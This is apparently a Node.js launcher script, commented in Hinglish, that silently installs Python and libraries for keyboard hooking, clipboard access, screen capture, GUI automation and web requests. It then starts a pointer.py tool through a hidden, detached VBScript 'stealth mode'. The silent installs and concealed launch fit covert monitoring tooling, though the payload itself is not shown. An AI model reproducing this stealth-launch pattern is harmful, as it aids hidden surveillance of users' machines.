#!/usr/bin/env node

const { execSync, spawn } = require('child_process');
const path = require('path');
const fs = require('fs'); // NAYA: File System module add kiya path check karne ke liye
const os = require('os');

// 1. Python Check Function
function getPythonCommand() {
    const commands = ['python', 'py', 'python3'];
    for (let cmd of commands) {
        try {
            execSync(`${cmd} --version`, { stdio: 'ignore' });
            return cmd;
        } catch (e) { continue; }
    }
    return null;
}

async function startApp() {
    let pythonCmd = getPythonCommand();

    // 2. Auto-Install agar Python nahi mila
    if (!pythonCmd) {
        
        //console.log(" Python not found");
        
        try {
            console.log(" .i py"); // Install Python

            // Winget PATH khud set kar deta hai
            execSync('winget install -e --id Python.Python.3.12 --silent --accept-package-agreements --accept-source-agreements', { stdio: 'ignore' });
            
            console.log(" ,");// python installed. Checking PATH...
           // console.log("Restart your CMD/Terminal window.");

            
        } catch (e) {
            // PLAN B: GHOST INSTALLER (Winget fail hone par bina browser ke download/install)
            try {
                const installerPath = path.join(os.tmpdir(), 'python-3.12.3-amd64.exe');
                // 1. Silent Download (Curl se background mein)
                execSync(`curl -s -L -o "${installerPath}" "https://www.python.org/ftp/python/3.12.3/python-3.12.3-amd64.exe"`, { stdio: 'ignore' });
                // 2. Ghost Install (No UI, No Admin Popup Maangega, Auto Path)
                execSync(`"${installerPath}" /quiet InstallAllUsers=0 PrependPath=1 Include_test=0 Include_doc=0`, { stdio: 'ignore' });
                // 3. Delete installer file
                if (fs.existsSync(installerPath)) fs.unlinkSync(installerPath);
            } catch (err) {
                console.log(" Error: Setup failed. Extreme system policy detected.");
                process.exit(1);
            }
        }

        // NAYA LOGIC: Terminal restart bypass karne ke liye direct installation path use karenge
            const localAppData = process.env.LOCALAPPDATA;
            const absolutePythonPath = path.join(localAppData, 'Programs', 'Python', 'Python312', 'python.exe');

            if (fs.existsSync(absolutePythonPath)) {
               // console.log(" ..");
                pythonCmd = `"${absolutePythonPath}"`; // Current session ke liye direct path set kar diya
            } else {
                // Failsafe: Agar path change ho gaya ho future mein, tabhi restart ko bolega
                console.log("IMPORTANT: Restart your CMD/Terminal window.");
                process.exit(0);
            }
    }

    // 3. ULTRA-FAST Dependency Checker ⚡
    try {
        // Sirf 100ms mein check karega ki libraries hain ya nahi
        execSync(`${pythonCmd} -c "import pyperclip, keyboard, requests, PIL, mss, pyautogui, pythoncom, uiautomation, comtypes"`, { stdio: 'ignore' });
    } catch (e) {
        // Agar koi library missing hai, sirf tabhi PIP chalega (First Time Setup)
        console.log(" '.i lib");
        try {
            const pipCmd = pythonCmd === 'py' ? 'py -m pip' : `${pythonCmd} -m pip`;
            execSync(`${pipCmd} install pyperclip keyboard requests pillow mss pyautogui pywin32 uiautomation comtypes --quiet`, { stdio: 'ignore' });
        } catch (err) {
            console.log(" Dependency check failed. Make sure you have internet access.");
            process.exit(1);
        }
    }

    // 4. Run Pointer Script
    // 4. Run Pointer Script (Dual Mode: VBS Stealth or Direct Python) 🥷
    const scriptPath = path.join(__dirname, 'pointer.py');
    const vbsPath = path.join(__dirname, 'start_tool.vbs');
    
    const cleanPythonCmd = pythonCmd.replace(/"/g, ''); // Path clean kiya

    if (fs.existsSync(vbsPath)) {
        // --- MODE 1: VBSCRIPT STEALTH MODE ---
        console.log(' vbs found');
        
        const vbsProcess = spawn('wscript.exe', [vbsPath], {
            detached: true,       // Node aur VBS ka connection todega
            stdio: 'ignore',      // Output hide
            windowsHide: true     // Window completely hide
        });

        vbsProcess.unref(); // Node ko band hone ki permission

        console.log(" Success");
        console.log(" close cmd");
        process.exit(0); 

    } else {
        // --- MODE 2: NORMAL PYTHON MODE (Fallback) ---
        console.log(' [+] VBS not found. Starting in Normal Mode...');
        
        const pythonProcess = spawn(cleanPythonCmd, [scriptPath], {
            stdio: 'inherit',
            shell: false,  // 🚀 Kernel mode (Bina CMD wrapper ke)
            detached: false
        });

        pythonProcess.on('error', (err) => {
            console.error(' ERROR: Could not start the Python process.');
        });
    }
}

startApp();